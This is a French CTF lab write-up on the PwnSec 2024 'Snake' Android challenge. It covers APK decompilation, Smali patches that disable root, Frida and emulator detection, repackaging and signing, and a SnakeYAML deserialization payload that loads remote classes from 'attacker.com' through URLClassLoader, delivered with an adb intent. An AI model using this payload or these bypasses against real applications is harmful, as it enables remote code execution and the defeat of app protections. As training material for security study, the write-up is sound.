# LAB 19 : Snake – PwnSec CTF 2024 Mobile Hard

## Introduction

Dans ce laboratoire, j’ai analysé une application Android vulnérable appelée **Snake** issue du challenge **PwnSec CTF 2024 – Mobile Hard**.

L’objectif principal était :
- d’analyser l’APK,
- contourner les protections de sécurité,
- comprendre le fonctionnement interne de l’application,
- exploiter une vulnérabilité SnakeYAML,
- puis récupérer le flag généré dynamiquement.

Ce laboratoire m’a permis de pratiquer :
- le reverse engineering Android,
- l’analyse statique avec Jadx,
- le patching Smali,
- l’exploitation de vulnérabilités de désérialisation,
- et l’analyse dynamique via adb logcat.

---

# 1. Objectif du challenge

Le challenge consistait à analyser une application Android protégée par plusieurs mécanismes de sécurité :
- détection root,
- détection d’émulateur,
- détection Frida.

L’application utilisait également SnakeYAML pour désérialiser un fichier YAML fourni via un Intent Android.

Le but final était d’exploiter ce mécanisme afin d’obtenir le flag caché.

---

# 2. Préparation de l’environnement

## Outils utilisés

| Outil | Utilisation |
|---|---|
| Jadx | Analyse statique Java |
| apktool | Décompilation Smali |
| adb | Communication avec Android |
| Android Emulator | Exécution de l’application |
| jarsigner | Signature APK |

## Décompilation de l’APK

```bash
apktool d snake.apk -o snake_dec
```

Ouverture de l’application dans Jadx :

```bash
jadx-gui snake.apk
```

---

# 3. Analyse statique approfondie avec Jadx

J’ai commencé par analyser les classes Java afin d’identifier :
- les protections anti-analyse,
- les activités exportées,
- le traitement des fichiers YAML,
- les appels natifs.

## Recherche des protections

Dans Jadx, j’ai recherché les mots-clés suivants :
- `Build.TAGS`
- `su`
- `frida`
- `isEmulator`
- `root`

Cela m’a permis d’identifier plusieurs méthodes responsables des vérifications de sécurité.

## Compréhension du flux de l’application

Le fonctionnement principal était le suivant :

```text
Intent → lecture fichier YAML → désérialisation SnakeYAML → fonction native → logcat
```

L’application recevait un fichier YAML via un Intent Android, puis le désérialisait avec SnakeYAML avant d’exécuter une fonction native générant le flag.

---

# 4. Patch Smali pour bypasser les protections

Après avoir localisé les méthodes de détection, j’ai modifié le code Smali afin de forcer les fonctions à retourner `false`.

## Exemple de modification

Code original :

```smali
const/4 v0, 0x1
return v0
```

Code modifié :

```smali
const/4 v0, 0x0
return v0
```

Cette modification permettait de désactiver :
- la détection root,
- la détection Frida,
- la détection d’émulateur.

---

## Reconstruction de l’APK

```bash
apktool b snake_dec -o snake_patched.apk
```

## Signature de l’APK

```bash
keytool -genkey -v -keystore mykey.keystore -alias snake -keyalg RSA -keysize 2048 -validity 10000
```

Puis :

```bash
jarsigner -keystore mykey.keystore snake_patched.apk snake
```

## Installation sur l’émulateur

```bash
adb install snake_patched.apk
```

---

# 5. Création du payload YAML

L’application utilisait SnakeYAML pour désérialiser le contenu du fichier fourni.

J’ai créé un payload YAML afin d’exploiter cette fonctionnalité.

## Payload utilisé

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://attacker.com/"]
  ]]
]
```

Le fichier a été enregistré sous :

```bash
payload.yaml
```

Puis transféré vers l’émulateur :

```bash
adb push payload.yaml /sdcard/Download/
```

---

# 6. Lancement de l’application avec un Intent

L’application devait être lancée avec un Intent spécifique afin de charger le fichier YAML.

Commande utilisée :

```bash
adb shell am start \
  -n com.pwnsec.snake/.MainActivity \
  -a android.intent.action.VIEW \
  -d file:///sdcard/Download/payload.yaml
```

Cette commande permettait à l’application de lire le fichier YAML depuis le stockage Android.

---

# 7. Récupération du flag via logcat

Le flag n’était pas affiché directement dans l’interface graphique.

Après exploitation réussie, il apparaissait dans les logs système Android.

## Commandes utilisées

```bash
adb logcat | grep -i "PWNSEC"
```

Ou :

```bash
adb logcat | grep -i "snake"
```

## Flag obtenu

```text
PWNSEC{W3'r3_N0t_T00l5_0f_The_g0v3rnm3n7_0R_4ny0n3_3ls3}
```

---

# Difficultés rencontrées

Les principales difficultés rencontrées durant ce laboratoire étaient :
- le contournement des protections anti-root et anti-Frida,
- la compréhension du fonctionnement SnakeYAML,
- l’analyse du flux Intent → YAML → native,
- le patching Smali.

Certaines protections nécessitaient plusieurs modifications avant d’obtenir une exécution correcte de l’application.

---

# Conclusion

Ce laboratoire m’a permis d’approfondir mes compétences en :
- reverse engineering Android,
- analyse d’APK,
- patching Smali,
- exploitation de vulnérabilités de désérialisation,
- analyse dynamique mobile.

